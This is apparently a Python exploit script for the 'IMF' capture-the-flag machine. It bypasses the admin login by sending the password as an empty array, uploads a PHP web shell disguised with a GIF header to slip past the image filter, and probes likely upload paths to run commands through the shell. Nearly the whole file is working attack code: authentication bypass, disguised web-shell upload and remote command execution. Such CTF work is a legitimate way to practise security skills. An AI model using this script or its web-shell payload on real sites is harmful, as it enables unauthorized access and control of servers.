#!/usr/bin/env python3
"""IMF CTF - Execute uploaded webshell"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

# Upload shell with backtick exec - GIF header + PHP
gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
shell_content = gif_header + b'<?=`$_GET[1]`?>'

r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('shell.gif', shell_content, 'image/gif')})
# Extract hash
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
file_hash = m.group(1) if m else 'unknown'
print(f"Uploaded shell, hash: {file_hash}")

# Try to find the file - common upload directories
paths = [
    f'uploads/{file_hash}.gif',
    f'upload/{file_hash}.gif',
    f'images/{file_hash}.gif',
    f'{file_hash}.gif',
    f'uploads/{file_hash}',
    f'upload/{file_hash}',
    f'../uploads/{file_hash}.gif',
    f'uploads/{file_hash}.php',
]

for path in paths:
    url = f'http://192.168.1.113/imfadministrator/{path}'
    r = s.get(url)
    if r.status_code == 200 and len(r.content) > 10:
        print(f"FOUND: {url} ({r.status_code}, {len(r.content)} bytes)")
        # Try executing command
        r = s.get(f'{url}?1=id')
        print(f"  Exec 'id': {r.text[:200]}")
        break
    else:
        # Also try from webroot
        url2 = f'http://192.168.1.113/{path}'
        r2 = s.get(url2)
        if r2.status_code == 200 and len(r2.content) > 10:
            print(f"FOUND: {url2} ({r2.status_code}, {len(r2.content)} bytes)")
            r2 = s.get(f'{url2}?1=id')
            print(f"  Exec 'id': {r2.text[:200]}")
            break

# Also try gobuster-style search for upload directory
print("\n=== Searching for upload directory ===")
for d in ['uploads', 'upload', 'files', 'tmp', 'data', 'media']:
    for base in [f'http://192.168.1.113/imfadministrator/{d}/', f'http://192.168.1.113/{d}/']:
        r = s.get(base)
        if r.status_code != 404:
            print(f"{base}: {r.status_code} ({len(r.content)} bytes)")

# The file might need to be accessed as PHP to execute
# Try .gif extension - Apache might need AddHandler to execute PHP in .gif
# Let's check if there's an .htaccess creating this
print("\n=== Trying direct hash paths ===")
for ext in ['.gif', '.php', '.php.gif', '']:
    url = f'http://192.168.1.113/imfadministrator/uploads/{file_hash}{ext}'
    r = s.get(url)
    if r.status_code != 404:
        print(f"{url}: {r.status_code} ({len(r.content)}b)")
        if r.status_code == 200:
            r2 = s.get(f'{url}?1=id')
            content = r2.text if len(r2.text) < 200 else r2.text[:200]
            print(f"  With ?1=id: {content}")
